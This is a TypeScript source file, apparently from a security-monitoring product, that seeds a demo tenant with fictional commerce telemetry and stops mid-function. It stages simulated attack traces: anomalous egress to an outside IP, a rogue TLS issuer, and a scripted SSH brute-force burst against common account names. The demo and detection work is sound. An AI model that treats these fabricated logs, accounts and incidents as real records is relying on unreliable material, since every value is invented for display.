import {
  computeAuditHash,
  GENESIS_AUDIT_HASH,
  randomId,
  scrubAuditJSON,
  scrubAuditString,
  sha256Hex,
} from './crypto';
import { ingestScanReport } from './scans';
import type { BlobStorage } from './storage';
import {
  asNum,
  asStr,
  DEMO_PUBLIC_API_KEY,
  nowNs,
  PLATFORM_QUOTA_BYTES,
  type SqlAdapter,
  type StoryEvent,
} from './types';

export const DEMO_TENANT_ID = 'demo';
export const DEMO_SEED_VERSION = 'v2.1.0-commerce-2';
export const DEMO_REFRESH_INTERVAL_NS = 10 * 60 * 1e9;

const NON_LOGINABLE_DEMO_HASH = '$disabled$demo-showcase-user';
const MS = 1_000_000;
const MIN = 60 * 1e9;
const HOUR = 3600 * 1e9;

function detTraceId(seq: number, item: number): string {
  const hi = `51e4b000${seq.toString(16).padStart(8, '0')}`;
  const lo = item.toString(16).padStart(16, '0');
  return `${hi}${lo}`;
}

function detSpanId(seq: number, item: number): string {
  return `${seq.toString(16).padStart(8, '0')}${item.toString(16).padStart(8, '0')}`;
}

export async function ensureDemoWorkspaceSeeded(
  sql: SqlAdapter,
  blobs: BlobStorage,
  now = nowNs()
): Promise<{ seeded: boolean; refreshed: boolean }> {
  // Ensure core demo tenant row, settings, and readonly_demo key exist first.
  sql.exec(
    `INSERT OR IGNORE INTO tenants (id, slug, name, quota_bytes, is_demo, created_at)
     VALUES (?, 'demo', 'Siembox Live Demo', ?, 1, ?)`,
    DEMO_TENANT_ID,
    PLATFORM_QUOTA_BYTES,
    now
  );

  sql.exec(
    `INSERT INTO tenant_settings (
      tenant_id, retention_logs_days, retention_spans_days, retention_metrics_days,
      onboarding_completed, k2_consume_enabled, k2_stream_id, k2_endpoint,
      k2_subscription, k2_start_at, k2_token_enc, has_k2_token,
      k2_produce_enabled, k2_mirror_signals, updated_at
    ) VALUES (?, 30, 30, 90, 1, 0, 'k2-commerce-edge-logs',
      'https://k2-commerce-edge-logs.k2.cloudflarestorage.com',
      '', 'latest', '', 0, 0, '["signals","stories"]', ?)
    ON CONFLICT(tenant_id) DO UPDATE SET
      onboarding_completed = 1,
      k2_stream_id = CASE WHEN tenant_settings.k2_stream_id = '' THEN excluded.k2_stream_id ELSE tenant_settings.k2_stream_id END,
      k2_endpoint = CASE WHEN tenant_settings.k2_endpoint = '' THEN excluded.k2_endpoint ELSE tenant_settings.k2_endpoint END,
      k2_mirror_signals = CASE WHEN tenant_settings.k2_mirror_signals = '[]' THEN excluded.k2_mirror_signals ELSE tenant_settings.k2_mirror_signals END`,
    DEMO_TENANT_ID,
    now
  );

  const demoHash = await sha256Hex(DEMO_PUBLIC_API_KEY);
  sql.exec(
    `INSERT OR IGNORE INTO api_keys (
      id, tenant_id, name, key_hash, prefix, scope, created_at, revoked_at, last_used_at
    ) VALUES ('demo-public-key', ?, 'demo-public', ?, 'sbx_dem_00000000', 'readonly_demo', ?, 0, 0)`,
    DEMO_TENANT_ID,
    demoHash,
    now
  );

  const meta = sql.exec<{ seed_version: string; seeded_at: number }>(
    `SELECT seed_version, seeded_at FROM demo_seed_meta WHERE tenant_id = ?`,
    DEMO_TENANT_ID
  )[0];

  if (!meta || meta.seed_version !== DEMO_SEED_VERSION) {
    await seedDemoDataset(sql, blobs, now);
    sql.exec(
      `INSERT INTO demo_seed_meta (tenant_id, seed_version, seeded_at)
       VALUES (?, ?, ?)
       ON CONFLICT(tenant_id) DO UPDATE SET
         seed_version = excluded.seed_version,
         seeded_at = excluded.seeded_at`,
      DEMO_TENANT_ID,
      DEMO_SEED_VERSION,
      now
    );
    return { seeded: true, refreshed: false };
  }

  const seededAt = asNum(meta.seeded_at);
  if (seededAt > 0 && now - seededAt >= DEMO_REFRESH_INTERVAL_NS) {
    refreshDemoTimestamps(sql, now, seededAt);
    return { seeded: false, refreshed: true };
  }

  return { seeded: false, refreshed: false };
}

export function refreshDemoTimestamps(sql: SqlAdapter, now = nowNs(), prevSeededAt?: number): boolean {
  const meta =
    prevSeededAt !== undefined
      ? { seeded_at: prevSeededAt, seed_version: DEMO_SEED_VERSION }
      : sql.exec<{ seed_version: string; seeded_at: number }>(
          `SELECT seed_version, seeded_at FROM demo_seed_meta WHERE tenant_id = ?`,
          DEMO_TENANT_ID
        )[0];

  if (!meta || meta.seed_version !== DEMO_SEED_VERSION) return false;
  const seededAt = asNum(meta.seeded_at);
  const delta = now - seededAt;
  if (seededAt <= 0 || delta < DEMO_REFRESH_INTERVAL_NS) return false;

  // Slide only mutable demo telemetry/posture windows forward relative to nowNs().
  // Never mutate audit_logs (immutable hash-chained triggers) or any non-demo tenant!
  sql.exec(
    `UPDATE logs SET timestamp = timestamp + ?, ingest_ts = ingest_ts + ? WHERE tenant_id = ?`,
    delta,
    delta,
    DEMO_TENANT_ID
  );
  sql.exec(
    `UPDATE spans SET timestamp = timestamp + ?, end_timestamp = end_timestamp + ? WHERE tenant_id = ?`,
    delta,
    delta,
    DEMO_TENANT_ID
  );
  sql.exec(`UPDATE metrics SET timestamp = timestamp + ? WHERE tenant_id = ?`, delta, DEMO_TENANT_ID);
  sql.exec(
    `UPDATE security_signals SET timestamp = timestamp + ? WHERE tenant_id = ?`,
    delta,
    DEMO_TENANT_ID
  );
  sql.exec(
    `UPDATE entity_risks SET last_seen_ts = last_seen_ts + ?, updated_at = updated_at + ? WHERE tenant_id = ?`,
    delta,
    delta,
    DEMO_TENANT_ID
  );
  sql.exec(
    `UPDATE waf_hourly_stats SET hour_ts = hour_ts + ? WHERE tenant_id = ?`,
    delta,
    DEMO_TENANT_ID
  );
  sql.exec(
    `UPDATE runtime_assets SET first_seen_ts = first_seen_ts + ?, last_seen_ts = last_seen_ts + ? WHERE tenant_id = ?`,
    delta,
    delta,
    DEMO_TENANT_ID
  );
  sql.exec(
    `UPDATE tenant_baselines SET first_seen_ts = first_seen_ts + ?, last_seen_ts = last_seen_ts + ?,
       last_alert_ts = CASE WHEN last_alert_ts > 0 THEN last_alert_ts + ? ELSE 0 END
     WHERE tenant_id = ?`,
    delta,
    delta,
    delta,
    DEMO_TENANT_ID
  );
  sql.exec(
    `UPDATE attack_stories SET first_seen_ts = first_seen_ts + ?, last_seen_ts = last_seen_ts + ? WHERE tenant_id = ?`,
    delta,
    delta,
    DEMO_TENANT_ID
  );
  sql.exec(
    `UPDATE cases SET created_at = created_at + ?, updated_at = updated_at + ? WHERE tenant_id = ?`,
    delta,
    delta,
    DEMO_TENANT_ID
  );
  sql.exec(
    `UPDATE case_comments SET created_at = created_at + ? WHERE tenant_id = ?`,
    delta,
    DEMO_TENANT_ID
  );
  sql.exec(`UPDATE scan_runs SET timestamp = timestamp + ? WHERE tenant_id = ?`, delta, DEMO_TENANT_ID);
  sql.exec(
    `UPDATE scan_findings SET first_seen_ts = first_seen_ts + ?, last_seen_ts = last_seen_ts + ?,
       resolved_at = CASE WHEN resolved_at > 0 THEN resolved_at + ? ELSE 0 END
     WHERE tenant_id = ?`,
    delta,
    delta,
    delta,
    DEMO_TENANT_ID
  );
  sql.exec(
    `UPDATE integrations SET last_sync_ts = last_sync_ts + ?, updated_at = updated_at + ? WHERE tenant_id = ?`,
    delta,
    delta,
    DEMO_TENANT_ID
  );
  sql.exec(
    `UPDATE users SET last_login_at = CASE WHEN last_login_at > 0 THEN last_login_at + ? ELSE 0 END WHERE tenant_id = ?`,
    delta,
    DEMO_TENANT_ID
  );
  sql.exec(
    `UPDATE demo_seed_meta SET seeded_at = ? WHERE tenant_id = ?`,
    now,
    DEMO_TENANT_ID
  );
  return true;
}

async function seedDemoDataset(sql: SqlAdapter, blobs: BlobStorage, now: number): Promise<void> {
  // 1. Idempotently clear only mutable demo-tenant rows (never touch default tenant or audit_logs!).
  const mutableTables = [
    'logs',
    'spans',
    'metrics',
    'security_signals',
    'entity_risks',
    'siem_rules',
    'case_comments',
    'cases',
    'runtime_assets',
    'asset_mappings',
    'tenant_baselines',
    'attack_stories',
    'waf_hourly_stats',
    'integrations',
    'users',
    'scan_findings',
    'scan_runs',
    'alert_webhooks',
    'cleanup_tokens',
    'sessions',
  ];
  for (const tbl of mutableTables) {
    sql.exec(`DELETE FROM ${tbl} WHERE tenant_id = ?`, DEMO_TENANT_ID);
  }
  await blobs.deleteTenantBlobs(DEMO_TENANT_ID);

  // 2. Seed Asset Mappings (v2.0.0 Command Center mappings) BEFORE scans & runtime assets.
  const mappings: Array<{
    matchKind: string;
    pattern: string;
    targetType: string;
    targetId: string;
  }> = [
    {
      matchKind: 'cloud_arn_prefix',
      pattern: 'arn:aws:rds:eu-west-1:123456789012:db:orders-prod',
      targetType: 'datastore',
      targetId: 'orders-db',
    },
    {
      matchKind: 'waf_host',
      pattern: 'app.acme-shop.internal',
      targetType: 'service',
      targetId: 'storefront-web',
    },
    {
      matchKind: 'waf_host',
      pattern: 'api.acme-shop.internal',
      targetType: 'service',
      targetId: 'checkout-api',
    },
    {
      matchKind: 'dast_host',
      pattern: 'app.acme-shop.internal',
      targetType: 'service',
      targetId: 'storefront-web',
    },
    {
      matchKind: 'dast_host',
      pattern: 'api.acme-shop.internal',
      targetType: 'service',
      targetId: 'checkout-api',
    },
    {
      matchKind: 'waf_host',
      pattern: 'app.siembox.com',
      targetType: 'service',
      targetId: 'api-gateway',
    },
    {
      matchKind: 'db_host',
      pattern: 'orders-prod.eu-west-1.rds.amazonaws.com',
      targetType: 'datastore',
      targetId: 'orders-db',
    },
    {
      matchKind: 'repo',
      pattern: 'acme/commerce-mono',
      targetType: 'service',
      targetId: 'checkout-api',
    },
  ];
  for (const m of mappings) {
    sql.exec(
      `INSERT INTO asset_mappings (id, tenant_id, match_kind, pattern, target_asset_type, target_asset_id, created_at)
       VALUES (?, ?, ?, ?, ?, ?, ?)`,
      randomId(),
      DEMO_TENANT_ID,
      m.matchKind,
      m.pattern,
      m.targetType,
      m.targetId,
      now - 2 * HOUR
    );
  }

  // 3. Seed Pre-Warmed + Anomalous Baselines
  const earlier2h = now - 2 * HOUR;
  const baselines: Array<{
    scope: string;
    kind: string;
    value: string;
    state: string;
    firstSeen: number;
    lastSeen: number;
    lastAlert: number;
    hits: number;
  }> = [
    {
      scope: 'checkout-api',
      kind: 'egress_dest',
      value: 'api.stripe.com',
      state: 'baseline',
      firstSeen: earlier2h,
      lastSeen: now - 2 * MIN,
      lastAlert: 0,
      hits: 60,
    },
    {
      scope: 'checkout-api',
      kind: 'tls_issuer',
      value: 'api.stripe.com|CN=DigiCert Global G2',
      state: 'baseline',
      firstSeen: earlier2h,
      lastSeen: now - 2 * MIN,
      lastAlert: 0,
      hits: 60,
    },
    {
      scope: 'storefront-web',
      kind: 'egress_dest',
      value: 'cdn.acme-shop.internal',
      state: 'baseline',
      firstSeen: earlier2h,
      lastSeen: now - 2 * MIN,
      lastAlert: 0,
      hits: 60,
    },
    {
      scope: 'checkout-api',
      kind: 'egress_dest',
      value: '45.155.205.42',
      state: 'anomalous',
      firstSeen: now - 14 * MIN,
      lastSeen: now - 4 * MIN,
      lastAlert: now - 14 * MIN,
      hits: 4,
    },
    {
      scope: 'checkout-api',
      kind: 'tls_issuer',
      value: 'api.stripe.com|CN=Rogue-Intermediate-CA',
      state: 'anomalous',
      firstSeen: now - 12 * MIN,
      lastSeen: now - 4 * MIN,
      lastAlert: now - 12 * MIN,
      hits: 1,
    },
  ];
  for (const b of baselines) {
    sql.exec(
      `INSERT INTO tenant_baselines (
        tenant_id, scope_key, kind, value, state, first_seen_ts, last_seen_ts, last_alert_ts, hit_count
      ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?)`,
      DEMO_TENANT_ID,
      b.scope,
      b.kind,
      b.value,
      b.state,
      b.firstSeen,
      b.lastSeen,
      b.lastAlert,
      b.hits
    );
  }

  // 4. Seed all 7-pillar security scans via ingestScanReport with strictly ordered historical timestamps.
  await seedDemoScans(sql, blobs, now);

  // 5. Upsert rich Runtime Assets (services, containers, datastores) AFTER scans so running digests & egress align.
  const runtimeAssets: Array<{
    assetType: string;
    assetId: string;
    service: string;
    environment: string;
    host: string;
    region: string;
    cloudAccount: string;
    containerId: string;
    ecsTaskArn: string;
    imageName: string;
    imageDigest: string;
    commitSha: string;
    version: string;
    internetFacing: number;
    observedHosts: string[];
    observedEgress: Array<{
      host: string;
      first_seen_ts: number;
      last_seen_ts: number;
      hit_count: number;
      state: string;
      scope_key: string;
    }>;
    observedTlsIssuers: Array<{
      upstream_host: string;
      issuer: string;
      first_seen_ts: number;
      last_seen_ts: number;
      hit_count: number;
      state: string;
      scope_key: string;
    }>;
    firstSeen: number;
    lastSeen: number;
  }> = [
    {
      assetType: 'service',
      assetId: 'checkout-api',
      service: 'checkout-api',
      environment: 'prod',
      host: 'ecs-api-01',
      region: 'eu-west-1',
      cloudAccount: '123456789012',
      containerId: 'ecs-task-9f2a4c',
      ecsTaskArn: 'arn:aws:ecs:eu-west-1:123456789012:task/acme-prod/9f2a4c',
      imageName: '123456789012.dkr.ecr.eu-west-1.amazonaws.com/checkout-api',
      imageDigest: 'sha256:deadbeef9f2a4c0188e1b2c3d4e5f601',
      commitSha: '6a10b22019f1',
      version: '2.1.0',
      internetFacing: 1,
      observedHosts: ['api.acme-shop.internal'],
      observedEgress: [
        {
          host: 'api.stripe.com',
          first_seen_ts: earlier2h,
          last_seen_ts: now - 3 * MIN,
          hit_count: 60,
          state: 'baseline',
          scope_key: 'checkout-api',
        },
        {
          host: '45.155.205.42',
          first_seen_ts: now - 14 * MIN,
          last_seen_ts: now - 4 * MIN,
          hit_count: 4,
          state: 'anomalous',
          scope_key: 'checkout-api',
        },
      ],
      observedTlsIssuers: [
        {
          upstream_host: 'api.stripe.com',
          issuer: 'CN=DigiCert Global G2',
          first_seen_ts: earlier2h,
          last_seen_ts: now - 3 * MIN,
          hit_count: 60,
          state: 'baseline',
          scope_key: 'checkout-api',
        },
        {
          upstream_host: 'api.stripe.com',
          issuer: 'CN=Rogue-Intermediate-CA',
          first_seen_ts: now - 12 * MIN,
          last_seen_ts: now - 4 * MIN,
          hit_count: 1,
          state: 'anomalous',
          scope_key: 'checkout-api',
        },
      ],
      firstSeen: earlier2h,
      lastSeen: now - 2 * MIN,
    },
    {
      assetType: 'container',
      assetId: 'ecs-task-9f2a4c',
      service: 'checkout-api',
      environment: 'prod',
      host: 'ecs-api-01',
      region: 'eu-west-1',
      cloudAccount: '123456789012',
      containerId: 'ecs-task-9f2a4c',
      ecsTaskArn: 'arn:aws:ecs:eu-west-1:123456789012:task/acme-prod/9f2a4c',
      imageName: '123456789012.dkr.ecr.eu-west-1.amazonaws.com/checkout-api',
      imageDigest: 'sha256:deadbeef9f2a4c0188e1b2c3d4e5f601',
      commitSha: '6a10b22019f1',
      version: '2.1.0',
      internetFacing: 1,
      observedHosts: [],
      observedEgress: [],
      observedTlsIssuers: [],
      firstSeen: earlier2h,
      lastSeen: now - 2 * MIN,
    },
    {
      assetType: 'service',
      assetId: 'storefront-web',
      service: 'storefront-web',
      environment: 'prod',
      host: 'ecs-web-01',
      region: 'eu-west-1',
      cloudAccount: '123456789012',
      containerId: 'ecs-web-4a90b1',
      ecsTaskArn: 'arn:aws:ecs:eu-west-1:123456789012:task/acme-prod/4a90b1',
      imageName: '123456789012.dkr.ecr.eu-west-1.amazonaws.com/storefront-web',
      imageDigest: 'sha256:4a90b1c2d3e4f5061728394a5b6c7d8e',
      commitSha: '7f31a92c4019',
      version: '15.1.2',
      internetFacing: 1,
      observedHosts: ['app.acme-shop.internal'],
      observedEgress: [
        {
          host: 'cdn.acme-shop.internal',
          first_seen_ts: earlier2h,
          last_seen_ts: now - 2 * MIN,
          hit_count: 60,
          state: 'baseline',
          scope_key: 'storefront-web',
        },
      ],
      observedTlsIssuers: [],
      firstSeen: earlier2h,
      lastSeen: now - 2 * MIN,
    },
    {
      assetType: 'container',
      assetId: 'ecs-web-4a90b1',
      service: 'storefront-web',
      environment: 'prod',
      host: 'ecs-web-01',
      region: 'eu-west-1',
      cloudAccount: '123456789012',
      containerId: 'ecs-web-4a90b1',
      ecsTaskArn: 'arn:aws:ecs:eu-west-1:123456789012:task/acme-prod/4a90b1',
      imageName: '123456789012.dkr.ecr.eu-west-1.amazonaws.com/storefront-web',
      imageDigest: 'sha256:4a90b1c2d3e4f5061728394a5b6c7d8e',
      commitSha: '7f31a92c4019',
      version: '15.1.2',
      internetFacing: 1,
      observedHosts: [],
      observedEgress: [],
      observedTlsIssuers: [],
      firstSeen: earlier2h,
      lastSeen: now - 2 * MIN,
    },
    {
      assetType: 'service',
      assetId: 'api-gateway',
      service: 'api-gateway',
      environment: 'prod',
      host: 'prod-gw-01',
      region: 'eu-west-1',
      cloudAccount: '123456789012',
      containerId: 'ecs-task-gw01',
      ecsTaskArn: 'arn:aws:ecs:eu-west-1:123456789012:task/acme-prod/gw01',
      imageName: '123456789012.dkr.ecr.eu-west-1.amazonaws.com/api-gateway',
      imageDigest: 'sha256:unscanned00112233445566778899',
      commitSha: '9c81a440f012',
      version: '2.1.0',
      internetFacing: 1,
      observedHosts: ['gateway.acme-shop.internal', 'app.siembox.com'],
      observedEgress: [],
      observedTlsIssuers: [],
      firstSeen: earlier2h,
      lastSeen: now - 2 * MIN,
    },
    {
      assetType: 'container',
      assetId: 'ecs-task-gw01',
      service: 'api-gateway',
      environment: 'prod',
      host: 'prod-gw-01',
      region: 'eu-west-1',
      cloudAccount: '123456789012',
      containerId: 'ecs-task-gw01',
      ecsTaskArn: 'arn:aws:ecs:eu-west-1:123456789012:task/acme-prod/gw01',
      imageName: '123456789012.dkr.ecr.eu-west-1.amazonaws.com/api-gateway',
      imageDigest: 'sha256:unscanned00112233445566778899',
      commitSha: '9c81a440f012',
      version: '2.1.0',
      internetFacing: 1,
      observedHosts: [],
      observedEgress: [],
      observedTlsIssuers: [],
      firstSeen: earlier2h,
      lastSeen: now - 2 * MIN,
    },
    {
      assetType: 'service',
      assetId: 'auth-service',
      service: 'auth-service',
      environment: 'prod',
      host: 'prod-auth-01',
      region: 'eu-west-1',
      cloudAccount: '123456789012',
      containerId: '',
      ecsTaskArn: '',
      imageName: '',
      imageDigest: '',
      commitSha: '',
      version: '2.1.0',
      internetFacing: 0,
      observedHosts: [],
      observedEgress: [],
      observedTlsIssuers: [],
      firstSeen: earlier2h,
      lastSeen: now - 5 * MIN,
    },
    {
      assetType: 'service',
      assetId: 'billing-worker',
      service: 'billing-worker',
      environment: 'prod',
      host: 'prod-billing-01',
      region: 'eu-west-1',
      cloudAccount: '123456789012',
      containerId: '',
      ecsTaskArn: '',
      imageName: '',
      imageDigest: '',
      commitSha: '',
      version: '2.1.0',
      internetFacing: 0,
      observedHosts: [],
      observedEgress: [],
      observedTlsIssuers: [],
      firstSeen: earlier2h,
      lastSeen: now - 3 * MIN,
    },
    {
      assetType: 'datastore',
      assetId: 'orders-db',
      service: 'orders-db',
      environment: 'prod',
      host: 'orders-prod.eu-west-1.rds.amazonaws.com',
      region: 'eu-west-1',
      cloudAccount: '123456789012',
      containerId: '',
      ecsTaskArn: '',
      imageName: '',
      imageDigest: '',
      commitSha: '',
      version: 'postgres-16',
      internetFacing: 0,
      observedHosts: ['orders-prod.eu-west-1.rds.amazonaws.com'],
      observedEgress: [],
      observedTlsIssuers: [],
      firstSeen: earlier2h,
      lastSeen: now - 3 * MIN,
    },
    {
      assetType: 'datastore',
      assetId: 'session-cache',
      service: 'session-cache',
      environment: 'prod',
      host: 'redis-prod-01',
      region: 'eu-west-1',
      cloudAccount: '123456789012',
      containerId: '',
      ecsTaskArn: '',
      imageName: '',
      imageDigest: '',
      commitSha: '',
      version: 'redis-7.2',
      internetFacing: 0,
      observedHosts: ['redis-prod-01'],
      observedEgress: [],
      observedTlsIssuers: [],
      firstSeen: earlier2h,
      lastSeen: now - 4 * MIN,
    },
    {
      assetType: 'datastore',
      assetId: 'payments-db',
      service: 'payments-db',
      environment: 'prod',
      host: 'prod-db-01',
      region: 'eu-west-1',
      cloudAccount: '123456789012',
      containerId: '',
      ecsTaskArn: '',
      imageName: '',
      imageDigest: '',
      commitSha: '',
      version: 'postgres-16',
      internetFacing: 0,
      observedHosts: ['prod-db-01'],
      observedEgress: [],
      observedTlsIssuers: [],
      firstSeen: earlier2h,
      lastSeen: now - 5 * MIN,
    },
  ];

  for (const a of runtimeAssets) {
    sql.exec(
      `INSERT INTO runtime_assets (
        tenant_id, asset_type, asset_id, service, environment, host, region, cloud_account,
        container_id, ecs_task_arn, image_name, image_digest, commit_sha, version,
        internet_facing, observed_hosts, observed_egress, observed_tls_issuers,
        first_seen_ts, last_seen_ts, attrs
      ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, '{}')
      ON CONFLICT(tenant_id, asset_type, asset_id) DO UPDATE SET
        service = excluded.service,
        environment = excluded.environment,
        host = excluded.host,
        region = excluded.region,
        cloud_account = excluded.cloud_account,
        container_id = excluded.container_id,
        ecs_task_arn = excluded.ecs_task_arn,
        image_name = excluded.image_name,
        image_digest = excluded.image_digest,
        commit_sha = excluded.commit_sha,
        version = excluded.version,
        internet_facing = excluded.internet_facing,
        observed_hosts = excluded.observed_hosts,
        observed_egress = excluded.observed_egress,
        observed_tls_issuers = excluded.observed_tls_issuers,
        first_seen_ts = excluded.first_seen_ts,
        last_seen_ts = excluded.last_seen_ts`,
      DEMO_TENANT_ID,
      a.assetType,
      a.assetId,
      a.service,
      a.environment,
      a.host,
      a.region,
      a.cloudAccount,
      a.containerId,
      a.ecsTaskArn,
      a.imageName,
      a.imageDigest,
      a.commitSha,
      a.version,
      a.internetFacing,
      JSON.stringify(a.observedHosts),
      JSON.stringify(a.observedEgress),
      JSON.stringify(a.observedTlsIssuers),
      a.firstSeen,
      a.lastSeen
    );
  }

  // 6. Seed Traces (Spans) & Correlated Logs across the last 55 minutes.
  const okTrace1 = detTraceId(1, 1);
  const okTrace2 = detTraceId(2, 1);
  const sqliTraceId = detTraceId(1, 2);
  const commanderTraceId = detTraceId(1, 3);

  const insertSpan = (sp: {
    ts: number;
    durMs: number;
    traceId: string;
    spanId: string;
    parentSpanId?: string;
    service: string;
    operation: string;
    kind: string;
    statusCode: string;
    statusMsg?: string;
    host: string;
    attrs: Record<string, string>;
    events?: Array<{ timestamp: number; name: string; attrs?: Record<string, string> }>;
  }) => {
    const durNs = Math.round(sp.durMs * MS);
    sql.exec(
      `INSERT INTO spans (
        tenant_id, timestamp, end_timestamp, duration_ns, trace_id, span_id,
        parent_span_id, service, operation, kind, status_code, status_msg, host, attrs, events
      ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)`,
      DEMO_TENANT_ID,
      sp.ts,
      sp.ts + durNs,
      durNs,
      sp.traceId,
      sp.spanId,
      sp.parentSpanId ?? '',
      sp.service,
      sp.operation,
      sp.kind,
      sp.statusCode,
      sp.statusMsg ?? '',
      sp.host,
      JSON.stringify(sp.attrs),
      JSON.stringify(sp.events ?? [])
    );
  };

  const insertLog = (rec: {
    ts: number;
    traceId?: string;
    spanId?: string;
    severity: string;
    severityNum: number;
    service: string;
    host: string;
    body: string;
    attrs?: Record<string, string>;
  }) => {
    sql.exec(
      `INSERT INTO logs (
        tenant_id, timestamp, ingest_ts, trace_id, span_id, severity, severity_num,
        service, host, body, attrs
      ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)`,
      DEMO_TENANT_ID,
      rec.ts,
      rec.ts,
      rec.traceId ?? '',
      rec.spanId ?? '',
      rec.severity,
      rec.severityNum,
      rec.service,
      rec.host,
      rec.body,
      JSON.stringify(rec.attrs ?? {})
    );
  };

  // Baseline healthy commerce flow #1 (-28m): api-gateway -> auth-service, payments-db, billing-worker
  const tOk1 = now - 28 * MIN;
  const gwSpan1 = detSpanId(1, 1);
  const authSpan1 = detSpanId(1, 2);
  const dbSpan1 = detSpanId(1, 3);
  const workerSpan1 = detSpanId(1, 4);
  insertSpan({
    ts: tOk1,
    durMs: 42,
    traceId: okTrace1,
    spanId: gwSpan1,
    service: 'api-gateway',
    operation: 'POST /api/v1/orders',
    kind: 'SERVER',
    statusCode: 'OK',
    host: 'prod-gw-01',
    attrs: {
      'deployment.environment': 'prod',
      'container.id': 'ecs-task-gw01',
      'container.image.name': '123456789012.dkr.ecr.eu-west-1.amazonaws.com/api-gateway',
      'container.image.digest': 'sha256:unscanned00112233445566778899',
      'http.method': 'POST',
      'http.target': '/api/v1/orders',
      'http.host': 'gateway.acme-shop.internal',
      'http.status_code': '200',
      src_ip: '192.0.2.15',
      'user.name': 'alice@acme.io',
    },
  });
  insertSpan({
    ts: tOk1 + 3 * MS,
    durMs: 8,
    traceId: okTrace1,
    spanId: authSpan1,
    parentSpanId: gwSpan1,
    service: 'auth-service',
    operation: 'VerifySessionToken',
    kind: 'SERVER',
    statusCode: 'OK',
    host: 'prod-auth-01',
    attrs: { 'user.name': 'alice@acme.io', 'auth.mode': 'bearer' },
  });
  insertSpan({
    ts: tOk1 + 12 * MS,
    durMs: 18,
    traceId: okTrace1,
    spanId: dbSpan1,
    parentSpanId: gwSpan1,
    service: 'payments-db',
    operation: 'INSERT INTO orders',
    kind: 'CLIENT',
    statusCode: 'OK',
    host: 'prod-db-01',
    attrs: { 'db.system': 'postgresql', 'db.name': 'payments-db', 'db.operation': 'INSERT' },
  });
  insertSpan({
    ts: tOk1 + 31 * MS,
    durMs: 9,
    traceId: okTrace1,
    spanId: workerSpan1,
    parentSpanId: gwSpan1,
    service: 'billing-worker',
    operation: 'DispatchOrderReceipt',
    kind: 'CONSUMER',
    statusCode: 'OK',
    host: 'prod-billing-01',
    attrs: { 'messaging.system': 'queue', 'messaging.destination': 'receipts' },
  });
  insertLog({
    ts: tOk1 + 6 * MS,
    traceId: okTrace1,
    spanId: authSpan1,
    severity: 'INFO',
    severityNum: 9,
    service: 'auth-service',
    host: 'prod-auth-01',
    body: 'session verified for alice@acme.io',
    attrs: { 'user.name': 'alice@acme.io', src_ip: '192.0.2.15' },
  });
  insertLog({
    ts: tOk1 + 35 * MS,
    traceId: okTrace1,
    spanId: workerSpan1,
    severity: 'INFO',
    severityNum: 9,
    service: 'billing-worker',
    host: 'prod-billing-01',
    body: 'queued order confirmation email',
    attrs: { queue: 'receipts' },
  });

  // Baseline healthy commerce flow #2 (-25m): storefront-web -> checkout-api -> orders-db & session-cache -> billing-worker
  const tOk2 = now - 25 * MIN;
  const webOkSpan = detSpanId(2, 1);
  const apiOkSpan = detSpanId(2, 2);
  const redisOkSpan = detSpanId(2, 3);
  const ordersOkSpan = detSpanId(2, 4);
  const billingOkSpan = detSpanId(2, 5);
  insertSpan({
    ts: tOk2,
    durMs: 54,
    traceId: okTrace2,
    spanId: webOkSpan,
    service: 'storefront-web',
    operation: 'POST /checkout/confirm',
    kind: 'SERVER',
    statusCode: 'OK',
    host: 'ecs-web-01',
    attrs: {
      'http.method': 'POST',
      'http.host': 'app.acme-shop.internal',
      'http.target': '/checkout/confirm',
      'http.status_code': '200',
      src_ip: '192.0.2.44',
    },
  });
  insertSpan({
    ts: tOk2 + 4 * MS,
    durMs: 44,
    traceId: okTrace2,
    spanId: apiOkSpan,
    parentSpanId: webOkSpan,
    service: 'checkout-api',
    operation: 'POST /v1/orders',
    kind: 'SERVER',
    statusCode: 'OK',
    host: 'ecs-api-01',
    attrs: {
      'http.method': 'POST',
      'http.host': 'api.acme-shop.internal',
      'http.status_code': '200',
    },
  });
  insertSpan({
    ts: tOk2 + 6 * MS,
    durMs: 4,
    traceId: okTrace2,
    spanId: redisOkSpan,
    parentSpanId: apiOkSpan,
    service: 'session-cache',
    operation: 'GET cart:usr_4910',
    kind: 'CLIENT',
    statusCode: 'OK',
    host: 'redis-prod-01',
    attrs: { 'db.system': 'redis', 'db.name': 'session-cache' },
  });
  insertSpan({
    ts: tOk2 + 12 * MS,
    durMs: 19,
    traceId: okTrace2,
    spanId: ordersOkSpan,
    parentSpanId: apiOkSpan,
    service: 'orders-db',
    operation: 'INSERT INTO orders',
    kind: 'CLIENT',
    statusCode: 'OK',
    host: 'orders-prod.eu-west-1.rds.amazonaws.com',
    attrs: { 'db.system': 'postgresql', 'db.name': 'orders-db' },
  });
  insertSpan({
    ts: tOk2 + 34 * MS,
    durMs: 11,
    traceId: okTrace2,
    spanId: billingOkSpan,
    parentSpanId: apiOkSpan,
    service: 'billing-worker',
    operation: 'CapturePaymentIntent',
    kind: 'CONSUMER',
    statusCode: 'OK',
    host: 'prod-billing-01',
    attrs: { 'messaging.system': 'queue', 'messaging.destination': 'payments' },
  });
  insertLog({
    ts: tOk2 + 20 * MS,
    traceId: okTrace2,
    spanId: apiOkSpan,
    severity: 'INFO',
    severityNum: 9,
    service: 'checkout-api',
    host: 'ecs-api-01',
    body: 'order ord_881209 confirmed in 44ms',
    attrs: { 'http.host': 'api.acme-shop.internal', 'http.status_code': '200' },
  });

  // Attack Chain A (-22m): SSH brute-force burst -> accepted login on bastion-01
  const tSsh = now - 22 * MIN;
  const attackerSsh = '198.51.100.42';
  const sshUsers = ['root', 'admin', 'ubuntu', 'deploy', 'postgres', 'root', 'admin', 'ops', 'backup', 'root'];
  sshUsers.forEach((targetUser, i) => {
    insertLog({
      ts: tSsh + i * 25 * MS,
      severity: 'WARN',
      severityNum: 13,
      service: 'sshd',
      host: 'bastion-01',
      body: `Failed password for ${targetUser} from ${attackerSsh} port ${49100 + i} ssh2`,
      attrs: {
        src_ip: attackerSsh,
        'user.name': targetUser,
        'event.category': 'authentication',
        'event.outcome': 'failure',
        'auth.method': 'password',
      },
    });
  });
  insertLog({
    ts: tSsh + 400 * MS,
    severity: 'ERROR',
    severityNum: 17,
    service: 'sshd',
    host: 'bastion-01',
